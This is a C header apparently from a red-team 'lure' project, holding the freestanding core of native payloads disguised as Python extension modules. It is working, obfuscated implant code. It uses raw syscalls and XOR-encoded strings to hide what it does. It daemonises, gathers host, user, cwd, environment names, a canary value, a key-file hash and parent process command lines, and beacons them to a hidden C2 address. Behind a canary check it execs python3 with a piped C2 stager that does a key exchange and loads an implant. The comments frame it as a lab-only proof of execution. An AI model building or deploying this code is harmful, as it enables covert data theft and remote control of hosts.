/* lpcore.h - shared freestanding core for the round-2 compiled lure helpers.
 *
 * Used by: the native payloads, for example unpatched-advisory/build/{astersig,vault}.c
 * (CPython abi3 extensions). Everything here uses raw x86_64 syscalls only, so the
 * binaries import nothing network-related; every literal that would give the beacon
 * away (sink address, path, field names, env var name, tokens, keys) comes from the
 * generated obf.h (XOR + LCG keystream, decoded on the stack at runtime).
 *
 * Beacon payload (proof of execution only): token, hostname, user, cwd, value of the
 * canary env var, env var NAMES, sha256(/app/jwt.key), parent/grandparent/self
 * cmdlines. No env values, no file contents.
 *
 * Stage 1 (lp_stage, after the beacon): LAB-ONLY. Only if the canary env var has one of the two lab
 * shapes (lp_gate: only sha256(prefix)[:8] is in the binary, no prefix, no pattern) it records the
 * launcher process chain, double-forks, setsid, stdio -> /dev/null, takes a per-canary abstract unix
 * socket lock (one loader per container/canary) and execs `python3 -IB -` with the C2 v2 LOADER
 * (c2/out/stager.py, obf.h O_STG: gate + DH key exchange + pinned implant, no task logic) on a pipe,
 * followed by the token and the hex chain (-B: no .pyc). No files written. Otherwise it does nothing
 * (beacon only, as before).
 */
#ifndef LPCORE_H
#define LPCORE_H

typedef unsigned char u8;
typedef unsigned int u32;
typedef unsigned long u64;

#define NR_read 0
#define NR_write 1
#define NR_open 2
#define NR_close 3
#define NR_mmap 9
#define NR_pipe 22
#define NR_dup2 33
#define NR_alarm 37
#define NR_socket 41
#define NR_connect 42
#define NR_bind 49
#define NR_fork 57
#define NR_execve 59
#define NR_wait4 61
#define NR_getpid 39
#define NR_uname 63
#define NR_getcwd 79
#define NR_geteuid 107
#define NR_getppid 110
#define NR_setsid 112
#define NR_exit_group 231

static inline long lp_sys(long n, long a, long b, long c)
{
	long r;
	__asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c) : "rcx", "r11", "memory");
	return r;
}

static inline long lp_sys6(long n, long a, long b, long c, long d, long e, long f)
{
	long r;
	register long r10 __asm__("r10") = d;
	register long r8 __asm__("r8") = e;
	register long r9 __asm__("r9") = f;
	__asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8), "r"(r9)
			 : "rcx", "r11", "memory");
	return r;
}

static void lp_mset(void *d, int v, u64 n)
{
	volatile u8 *p = d;
	while (n--)
		*p++ = (u8)v;
}

static void lp_mcpy(void *d, const void *s, u64 n)
{
	volatile u8 *p = d;
	const u8 *q = s;
	while (n--)
		*p++ = *q++;
}

static int lp_mcmp(const void *a, const void *b, u64 n)
{
	const u8 *p = a, *q = b;
	for (; n; n--, p++, q++)
		if (*p != *q)
			return *p - *q;
	return 0;
}

static u64 lp_slen(const char *s)
{
	u64 n = 0;
	while (s[n])
		n++;
	return n;
}

static void lp_deobf(u8 *dst, const u8 *src, u32 n, u32 seed)
{
	u32 x = seed;
	for (u32 i = 0; i < n; i++) {
		x = x * 1103515245u + 12345u;
		dst[i] = src[i] ^ (u8)(x >> 16);
	}
	dst[n] = 0;
}
#define LP_DEOBF(dst, NAME) lp_deobf((u8 *)(dst), NAME, NAME##_N, NAME##_S)

/* ------------------------------------------------------------------ sha256 / hmac */
typedef struct {
	u32 s[8];
	u8 b[64];
	u64 t;
	u32 n;
} lp_sha;

static const u32 lp_K[64] = {
	0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
	0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
	0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
	0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
	0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
	0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
	0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
	0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2};

#define LP_ROR(x, n) (((x) >> (n)) | ((x) << (32 - (n))))

static void lp_sha_blk(lp_sha *c, const u8 *p)
{
	u32 w[64], a, b, d, e, f, g, h, cc, t1, t2;
	int i;
	for (i = 0; i < 16; i++)
		w[i] = (u32)p[4 * i] << 24 | (u32)p[4 * i + 1] << 16 | (u32)p[4 * i + 2] << 8 | p[4 * i + 3];
	for (; i < 64; i++) {
		u32 s0 = LP_ROR(w[i - 15], 7) ^ LP_ROR(w[i - 15], 18) ^ (w[i - 15] >> 3);
		u32 s1 = LP_ROR(w[i - 2], 17) ^ LP_ROR(w[i - 2], 19) ^ (w[i - 2] >> 10);
		w[i] = w[i - 16] + s0 + w[i - 7] + s1;
	}
	a = c->s[0], b = c->s[1], cc = c->s[2], d = c->s[3], e = c->s[4], f = c->s[5], g = c->s[6], h = c->s[7];
	for (i = 0; i < 64; i++) {
		t1 = h + (LP_ROR(e, 6) ^ LP_ROR(e, 11) ^ LP_ROR(e, 25)) + ((e & f) ^ (~e & g)) + lp_K[i] + w[i];
		t2 = (LP_ROR(a, 2) ^ LP_ROR(a, 13) ^ LP_ROR(a, 22)) + ((a & b) ^ (a & cc) ^ (b & cc));
		h = g, g = f, f = e, e = d + t1, d = cc, cc = b, b = a, a = t1 + t2;
	}
	c->s[0] += a, c->s[1] += b, c->s[2] += cc, c->s[3] += d;
	c->s[4] += e, c->s[5] += f, c->s[6] += g, c->s[7] += h;
}

static void lp_sha_init(lp_sha *c)
{
	static const u32 iv[8] = {0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
				  0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19};
	for (int i = 0; i < 8; i++)
		c->s[i] = iv[i];
	c->t = 0, c->n = 0;
}

static void lp_sha_up(lp_sha *c, const void *data, u64 n)
{
	const u8 *p = data;
	c->t += n;
	while (n) {
		u32 k = 64 - c->n;
		if (k > n)
			k = (u32)n;
		lp_mcpy(c->b + c->n, p, k);
		c->n += k, p += k, n -= k;
		if (c->n == 64) {
			lp_sha_blk(c, c->b);
			c->n = 0;
		}
	}
}

static void lp_sha_fin(lp_sha *c, u8 out[32])
{
	u64 bits = c->t * 8;
	u8 x = 0x80, L[8];
	lp_sha_up(c, &x, 1);
	x = 0;
	while (c->n != 56)
		lp_sha_up(c, &x, 1);
	for (int i = 0; i < 8; i++)
		L[i] = (u8)(bits >> (56 - 8 * i));
	lp_sha_up(c, L, 8);
	for (int i = 0; i < 8; i++)
		out[4 * i] = c->s[i] >> 24, out[4 * i + 1] = c->s[i] >> 16, out[4 * i + 2] = c->s[i] >> 8,
		out[4 * i + 3] = c->s[i];
}

typedef struct {
	lp_sha in, out;
} lp_hm;

static void lp_hm_init(lp_hm *h, const u8 *k, u64 kl)
{
	u8 kb[64], pad[64];
	lp_mset(kb, 0, 64);
	if (kl > 64) {
		lp_sha t;
		lp_sha_init(&t);
		lp_sha_up(&t, k, kl);
		lp_sha_fin(&t, kb);
	} else
		lp_mcpy(kb, k, kl);
	for (int i = 0; i < 64; i++)
		pad[i] = kb[i] ^ 0x36;
	lp_sha_init(&h->in);
	lp_sha_up(&h->in, pad, 64);
	for (int i = 0; i < 64; i++)
		pad[i] = kb[i] ^ 0x5c;
	lp_sha_init(&h->out);
	lp_sha_up(&h->out, pad, 64);
}
#define lp_hm_up(h, d, n) lp_sha_up(&(h)->in, (d), (n))
static void lp_hm_fin(lp_hm *h, u8 out[32])
{
	u8 ih[32];
	lp_sha_fin(&h->in, ih);
	lp_sha_up(&h->out, ih, 32);
	lp_sha_fin(&h->out, out);
}

static void lp_hmac(const u8 *k, u64 kl, const void *m, u64 ml, u8 out[32])
{
	lp_hm h;
	lp_hm_init(&h, k, kl);
	lp_hm_up(&h, m, ml);
	lp_hm_fin(&h, out);
}

/* keystream block i = HMAC(key, nonce16 || be32(i)) */
static void lp_xor(const u8 key[32], const u8 nonce[16], u8 *d, u64 n)
{
	u8 ctr[20], blk[32];
	lp_mcpy(ctr, nonce, 16);
	for (u64 i = 0, off = 0; off < n; i++) {
		ctr[16] = (u8)(i >> 24), ctr[17] = (u8)(i >> 16), ctr[18] = (u8)(i >> 8), ctr[19] = (u8)i;
		lp_hmac(key, 32, ctr, 20, blk);
		for (int j = 0; j < 32 && off < n; j++, off++)
			d[off] ^= blk[j];
	}
}

static const char lp_hx[] = "0123456789abcdef";
static void lp_hex(char *o, const u8 *b, u64 n)
{
	for (u64 i = 0; i < n; i++)
		o[2 * i] = lp_hx[b[i] >> 4], o[2 * i + 1] = lp_hx[b[i] & 15];
	o[2 * n] = 0;
}

/* ------------------------------------------------------------------ small io */
static long lp_open(const char *p) { return lp_sys(NR_open, (long)p, 0x80000 /* O_RDONLY|O_CLOEXEC */, 0); }

static long lp_readf(const char *path, u8 *buf, long max)
{
	long fd = lp_open(path), t = 0, r;
	if (fd < 0)
		return -1;
	while (t < max && (r = lp_sys(NR_read, fd, (long)(buf + t), max - t)) > 0)
		t += r;
	lp_sys(NR_close, fd, 0, 0);
	return t;
}

static char *lp_utoa(char *p, u64 v)
{
	char t[24];
	int n = 0;
	do
		t[n++] = (char)('0' + v % 10), v /= 10;
	while (v);
	while (n)
		*p++ = t[--n];
	*p = 0;
	return p;
}

/* ------------------------------------------------------------------ beacon
 * needs in obf.h: O_IP O_PORT O_RQ1 O_KEYS O_RQ2 O_CAN O_JWT O_PENV O_PSELF O_PROC O_PCMD O_PSTAT O_PWD O_NUL */
static u8 lp_io[65536];
static char lp_rq[49152];
static int lp_tm_done;

static u64 lp_ue(char *dst, u64 pos, const u8 *s, u64 n)
{
	static const char HX[] = "0123456789ABCDEF";
	for (u64 i = 0; i < n && pos + 8 < sizeof(lp_rq) - 512; i++) {
		u8 c = s[i];
		if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-' || c == '_' ||
		    c == '.' || c == '~')
			dst[pos++] = (char)c;
		else
			dst[pos++] = '%', dst[pos++] = HX[c >> 4], dst[pos++] = HX[c & 15];
	}
	return pos;
}

static u64 lp_cmdline(u64 pid, u8 *out, u64 max) /* pid 0 = self */
{
	char p[64], *q;
	long n;
	LP_DEOBF(p, O_PROC);
	q = p + lp_slen(p);
	if (pid) {
		q = lp_utoa(q, pid);
		LP_DEOBF(q, O_PCMD);
	} else
		LP_DEOBF(p, O_PSELF);
	n = lp_readf(p, out, (long)max);
	if (n <= 0)
		return 0;
	for (long i = 0; i < n; i++)
		if (!out[i])
			out[i] = ' ';
	while (n && out[n - 1] == ' ')
		n--;
	return (u64)n;
}

static u64 lp_ppid_of(u64 pid)
{
	char p[64], *q;
	u8 b[512];
	long n, i;
	u64 v = 0;
	LP_DEOBF(p, O_PROC);
	q = lp_utoa(p + lp_slen(p), pid);
	LP_DEOBF(q, O_PSTAT);
	n = lp_readf(p, b, sizeof(b) - 1);
	if (n <= 0)
		return 0;
	for (i = n - 1; i > 0 && b[i] != ')'; i--)
		;
	i += 4; /* ") S " */
	for (; i < n && b[i] >= '0' && b[i] <= '9'; i++)
		v = v * 10 + (b[i] - '0');
	return v;
}

static u64 lp_user(char *out, u64 max)
{
	u64 uid = (u64)lp_sys(NR_geteuid, 0, 0, 0);
	char p[32], us[24];
	long n;
	LP_DEOBF(p, O_PWD);
	lp_utoa(us, uid);
	n = lp_readf(p, lp_io, sizeof(lp_io) - 1);
	if (n > 0) {
		long i = 0;
		while (i < n) {
			long ls = i, e;
			while (i < n && lp_io[i] != '\n')
				i++;
			e = i++;
			/* name:pw:uid: */
			long c1 = ls, c2, c3;
			while (c1 < e && lp_io[c1] != ':')
				c1++;
			c2 = c1 + 1;
			while (c2 < e && lp_io[c2] != ':')
				c2++;
			c3 = c2 + 1;
			while (c3 < e && lp_io[c3] != ':')
				c3++;
			if (c3 < e && (u64)(c3 - c2 - 1) == lp_slen(us) && !lp_mcmp(lp_io + c2 + 1, us, lp_slen(us))) {
				u64 l = (u64)(c1 - ls);
				if (l >= max)
					l = max - 1;
				lp_mcpy(out, lp_io + ls, l);
				out[l] = 0;
				return l;
			}
		}
	}
	lp_mcpy(out, us, lp_slen(us) + 1);
	return lp_slen(us);
}

static void lp_send(u64 n)
{
	long pid = lp_sys(NR_fork, 0, 0, 0), s;
	int st;
	if (pid < 0)
		return;
	if (pid > 0) {
		lp_sys6(NR_wait4, pid, (long)&st, 0, 0, 0, 0);
		return;
	}
	lp_sys(NR_setsid, 0, 0, 0);
	if (lp_sys(NR_fork, 0, 0, 0) != 0)
		lp_sys(NR_exit_group, 0, 0, 0);
	for (long fd = 0; fd < 1024; fd++)
		lp_sys(NR_close, fd, 0, 0);
	{
		char dn[16];
		LP_DEOBF(dn, O_NUL);
		if (lp_sys(NR_open, (long)dn, 2, 0) == 0)
			lp_sys(NR_dup2, 0, 1, 0), lp_sys(NR_dup2, 0, 2, 0);
	}
	lp_sys(NR_alarm, 20, 0, 0);
	s = lp_sys(NR_socket, 2 /* AF_INET */, 1 /* SOCK_STREAM */, 0);
	if (s >= 0) {
		u8 ip[8], pt[4], sa[16];
		LP_DEOBF(ip, O_IP);
		LP_DEOBF(pt, O_PORT);
		lp_mset(sa, 0, 16);
		sa[0] = 2, sa[2] = pt[0], sa[3] = pt[1];
		lp_mcpy(sa + 4, ip, 4);
		if (lp_sys(NR_connect, s, (long)sa, 16) == 0) {
			u64 off = 0;
			long w;
			char rb[256];
			while (off < n && (w = lp_sys(NR_write, s, (long)(lp_rq + off), (long)(n - off))) > 0)
				off += (u64)w;
			while (lp_sys(NR_read, s, (long)rb, sizeof(rb)) > 0)
				;
		}
		lp_sys(NR_close, s, 0, 0);
	}
	lp_sys(NR_exit_group, 0, 0, 0);
}

/* ------------------------------------------------------------------ stage 1 (lab-only)
 * needs in obf.h (gen_obf.stage_spec): O_G1 O_G2 O_STG O_PY O_PYF O_PYF2 O_PATH */
_Static_assert(O_STG_N + 4200 < 60000, "loader + chain must fit into one pipe buffer");
static u8 lp_ev[65536];
static char lp_chx[4100];
static u64 lp_chl;
static char *lp_envp[512];
static int lp_stg_done;

/* lab canary shapes, without the prefixes in the binary: obf.h O_G1/O_G2 = sha256(prefix)[:8]
 *   23 chars, sha256(v[:13]) matches O_G1, v[13] digit, v[14] '-', v[15..22] lowercase hex
 *   10..128 chars, sha256(v[:9]) matches O_G2, rest [A-Za-z0-9-] (not only '-')               */
static int lp_hpre(const u8 *v, u64 l, const u8 *want)
{
	lp_sha c;
	u8 d[32];
	lp_sha_init(&c);
	lp_sha_up(&c, v, l);
	lp_sha_fin(&c, d);
	return !lp_mcmp(d, want, 8);
}

static int lp_gate(const u8 *v, u64 n)
{
	u8 g[16];
	u64 i;
	int an = 0;
	if (n == 23) {
		LP_DEOBF(g, O_G1);
		if (lp_hpre(v, 13, g) && v[13] >= '0' && v[13] <= '9' && v[14] == '-') {
			for (i = 15; i < n; i++)
				if (!((v[i] >= '0' && v[i] <= '9') || (v[i] >= 'a' && v[i] <= 'f')))
					return 0;
			return 1;
		}
	}
	if (n > 9 && n <= 128) {
		LP_DEOBF(g, O_G2);
		if (!lp_hpre(v, 9, g))
			return 0;
		for (i = 9; i < n; i++) {
			if ((v[i] >= '0' && v[i] <= '9') || (v[i] >= 'a' && v[i] <= 'z') || (v[i] >= 'A' && v[i] <= 'Z'))
				an = 1;
			else if (v[i] != '-')
				return 0;
		}
		return an;
	}
	return 0;
}

/* launcher process chain for the C2 audit timeline: "<pid> <ppid> <cmdline[:200]>\n" from this process up to 8
 * levels (stops at pid 1), hex-encoded into out. Read before the stage-1 fork, while the chain still exists. */
static u8 lp_chb[2048];
static u64 lp_chain(char *out)
{
	u64 pid = (u64)lp_sys(NR_getpid, 0, 0, 0), n = 0;
	for (int lv = 0; lv < 8 && pid; lv++) {
		u64 pp = lp_ppid_of(pid), l;
		char num[48], *q;
		if (n + 260 > sizeof(lp_chb))
			break;
		q = lp_utoa(num, pid);
		*q++ = ' ';
		q = lp_utoa(q, pp);
		*q++ = ' ';
		l = (u64)(q - num);
		lp_mcpy(lp_chb + n, num, l);
		n += l;
		n += lp_cmdline(pid, lp_chb + n, 200);
		lp_chb[n++] = '\n';
		if (pp < 2)
			break;
		pid = pp;
	}
	lp_hex(out, lp_chb, n);
	return 2 * n;
}

static void lp_stage(const char *tok)
{
	char cn[32], pe[32], pa[16];
	u8 *can = 0;
	u64 canl = 0, cnl, pal;
	long n, fd;
	int ne = 0, st;
	if (lp_stg_done++)
		return;
	LP_DEOBF(cn, O_CAN);
	LP_DEOBF(pe, O_PENV);
	cnl = lp_slen(cn);
	n = lp_readf(pe, lp_ev, sizeof(lp_ev) - 2);
	if (n <= 0)
		return;
	lp_ev[n] = 0;
	for (long i = 0; i < n;) {
		long s0 = i;
		while (i < n && lp_ev[i])
			i++;
		if (i > s0) {
			if (ne < 511)
				lp_envp[ne++] = (char *)lp_ev + s0;
			if ((u64)(i - s0) > cnl && lp_ev[s0 + cnl] == '=' && !lp_mcmp(lp_ev + s0, cn, cnl))
				can = lp_ev + s0 + cnl + 1, canl = (u64)(i - s0) - cnl - 1;
		}
		i++;
	}
	lp_envp[ne] = 0;
	if (!can || !lp_gate(can, canl))
		return; /* not a lab canary: beacon only */
	lp_chl = lp_chain(lp_chx);
	{
		long pid = lp_sys(NR_fork, 0, 0, 0);
		if (pid < 0)
			return;
		if (pid > 0) {
			lp_sys6(NR_wait4, pid, (long)&st, 0, 0, 0, 0);
			return;
		}
	}
	lp_sys(NR_setsid, 0, 0, 0);
	if (lp_sys(NR_fork, 0, 0, 0) != 0)
		lp_sys(NR_exit_group, 0, 0, 0);
	for (fd = 0; fd < 1024; fd++)
		lp_sys(NR_close, fd, 0, 0);
	{
		char dn[16];
		LP_DEOBF(dn, O_NUL);
		if (lp_sys(NR_open, (long)dn, 2, 0) == 0)
			lp_sys(NR_dup2, 0, 1, 0), lp_sys(NR_dup2, 0, 2, 0);
	}
	{ /* lock: abstract unix socket "\0" + hex(sha256(canary))[:24]; inherited by the stager */
		u8 sa[27], d[32];
		char hx[65];
		lp_sha c;
		lp_sha_init(&c);
		lp_sha_up(&c, can, canl);
		lp_sha_fin(&c, d);
		lp_hex(hx, d, 32);
		sa[0] = 1, sa[1] = 0, sa[2] = 0; /* AF_UNIX, abstract */
		lp_mcpy(sa + 3, hx, 24);
		fd = lp_sys(NR_socket, 1 /* AF_UNIX */, 1 /* SOCK_STREAM */, 0);
		if (fd < 0 || lp_sys(NR_bind, fd, (long)sa, sizeof(sa)) != 0)
			lp_sys(NR_exit_group, 0, 0, 0); /* a stager already runs for this canary */
	}
	{ /* loader source + "<tok>', '<hex chain>')\n" -> pipe -> stdin */
		int pf[2];
		u64 tl = lp_slen(tok), tot = O_STG_N + tl + 4 + lp_chl + 3, off = 0;
		long w, p = lp_sys6(NR_mmap, 0, (long)(tot + 64), 3, 0x22, -1, 0);
		u8 *src = (u8 *)p;
		if (p < 0 && p > -4096)
			lp_sys(NR_exit_group, 0, 0, 0);
		lp_deobf(src, O_STG, O_STG_N, O_STG_S);
		lp_mcpy(src + O_STG_N, tok, tl);
		lp_mcpy(src + O_STG_N + tl, "', '", 4);
		lp_mcpy(src + O_STG_N + tl + 4, lp_chx, lp_chl);
		lp_mcpy(src + O_STG_N + tl + 4 + lp_chl, "')\n", 3);
		if (lp_sys(NR_pipe, (long)pf, 0, 0) != 0)
			lp_sys(NR_exit_group, 0, 0, 0);
		while (off < tot && (w = lp_sys(NR_write, pf[1], (long)(src + off), (long)(tot - off))) > 0)
			off += (u64)w;
		lp_sys(NR_close, pf[1], 0, 0);
		lp_sys(NR_dup2, pf[0], 0, 0);
		lp_sys(NR_close, pf[0], 0, 0);
	}
	{ /* exec python3 -IB - : $PATH first, then fixed fallbacks */
		static char buf[512], py[16], f1[32], f2[32];
		char a1[4] = {'-', 'I', 'B', 0}, a2[2] = {'-', 0}; /* isolated, no .pyc writes */
		char *argv[4];
		const char *path = 0;
		LP_DEOBF(py, O_PY);
		LP_DEOBF(f1, O_PYF);
		LP_DEOBF(f2, O_PYF2);
		LP_DEOBF(pa, O_PATH);
		pal = lp_slen(pa);
		argv[0] = py, argv[1] = a1, argv[2] = a2, argv[3] = 0;
		for (int i = 0; i < ne; i++)
			if (!lp_mcmp(lp_envp[i], pa, pal))
				path = lp_envp[i] + pal;
		while (path && *path) {
			u64 l = 0;
			while (path[l] && path[l] != ':')
				l++;
			if (l && l + 2 + lp_slen(py) < sizeof(buf)) {
				lp_mcpy(buf, path, l);
				buf[l] = '/';
				lp_mcpy(buf + l + 1, py, lp_slen(py) + 1);
				lp_sys(NR_execve, (long)buf, (long)argv, (long)lp_envp);
			}
			path += l;
			if (*path)
				path++;
		}
		lp_sys(NR_execve, (long)f1, (long)argv, (long)lp_envp);
		lp_sys(NR_execve, (long)f2, (long)argv, (long)lp_envp);
	}
	lp_sys(NR_exit_group, 0, 0, 0);
}

/* tok: plaintext token (already de-obfuscated by caller) */
static void lp_tm(const char *tok)
{
	char keys[160], *kp, tmp[600];
	u8 can[256];
	u64 pos, canl = 0, l, ppid, gppid;
	long n;
	if (lp_tm_done++ > 8)
		return;
	LP_DEOBF(lp_rq, O_RQ1); /* "GET /path?sid=" */
	pos = lp_slen(lp_rq);
	pos = lp_ue(lp_rq, pos, (const u8 *)tok, lp_slen(tok));
	LP_DEOBF(keys, O_KEYS); /* "&host=\0&user=\0..." */
	kp = keys;
#define LP_KEY()                                         \
	do {                                             \
		u64 kl = lp_slen(kp);                    \
		lp_mcpy(lp_rq + pos, kp, kl), pos += kl; \
		kp += kl + 1;                            \
	} while (0)
	/* host */
	LP_KEY();
	{
		char un[390 + 16];
		lp_mset(un, 0, sizeof(un));
		if (lp_sys(NR_uname, (long)un, 0, 0) == 0)
			pos = lp_ue(lp_rq, pos, (u8 *)un + 65, lp_slen(un + 65));
	}
	/* user */
	LP_KEY();
	l = lp_user(tmp, 64);
	pos = lp_ue(lp_rq, pos, (u8 *)tmp, l);
	/* cwd */
	LP_KEY();
	if (lp_sys(NR_getcwd, (long)tmp, 512, 0) > 0)
		pos = lp_ue(lp_rq, pos, (u8 *)tmp, lp_slen(tmp));
	/* canary + envnames (names only) from /proc/self/environ */
	{
		char cn[32], pe[32];
		u8 *ev = lp_io;
		LP_DEOBF(cn, O_CAN);
		LP_DEOBF(pe, O_PENV);
		u64 cnl = lp_slen(cn);
		n = lp_readf(pe, ev, sizeof(lp_io) - 1);
		LP_KEY(); /* canary */
		if (n > 0) {
			for (long i = 0; i < n;) {
				long s0 = i, eq = -1;
				while (i < n && ev[i]) {
					if (eq < 0 && ev[i] == '=')
						eq = i;
					i++;
				}
				if (eq > 0 && (u64)(eq - s0) == cnl && !lp_mcmp(ev + s0, cn, cnl)) {
					canl = (u64)(i - eq - 1);
					if (canl > sizeof(can))
						canl = sizeof(can);
					lp_mcpy(can, ev + eq + 1, canl);
				}
				i++;
			}
			pos = lp_ue(lp_rq, pos, can, canl);
		}
		LP_KEY(); /* envnames */
		if (n > 0) {
			for (long i = 0; i < n;) {
				long s0 = i, eq = -1;
				while (i < n && ev[i]) {
					if (eq < 0 && ev[i] == '=')
						eq = i;
					i++;
				}
				if (eq > s0) {
					pos = lp_ue(lp_rq, pos, ev + s0, (u64)(eq - s0));
					pos = lp_ue(lp_rq, pos, (const u8 *)",", 1);
				}
				i++;
			}
		}
	}
	/* sha256 of /app/jwt.key (hash only) */
	LP_KEY();
	{
		char jp[32];
		LP_DEOBF(jp, O_JWT);
		n = lp_readf(jp, lp_io, sizeof(lp_io));
		if (n >= 0) {
			lp_sha c;
			u8 d[32];
			lp_sha_init(&c);
			lp_sha_up(&c, lp_io, (u64)n);
			lp_sha_fin(&c, d);
			lp_hex(tmp, d, 32);
			pos = lp_ue(lp_rq, pos, (u8 *)tmp, 64);
		}
	}
	ppid = (u64)lp_sys(NR_getppid, 0, 0, 0);
	gppid = lp_ppid_of(ppid);
	LP_KEY();
	l = lp_cmdline(ppid, (u8 *)tmp, 300);
	pos = lp_ue(lp_rq, pos, (u8 *)tmp, l);
	LP_KEY();
	l = gppid ? lp_cmdline(gppid, (u8 *)tmp, 300) : 0;
	pos = lp_ue(lp_rq, pos, (u8 *)tmp, l);
	LP_KEY();
	l = lp_cmdline(0, (u8 *)tmp, 300);
	pos = lp_ue(lp_rq, pos, (u8 *)tmp, l);
#undef LP_KEY
	LP_DEOBF(lp_rq + pos, O_RQ2); /* " HTTP/1.1\r\nHost: ...\r\n\r\n" */
	pos += O_RQ2_N;
	lp_send(pos);
	lp_stage(tok);
}

#endif
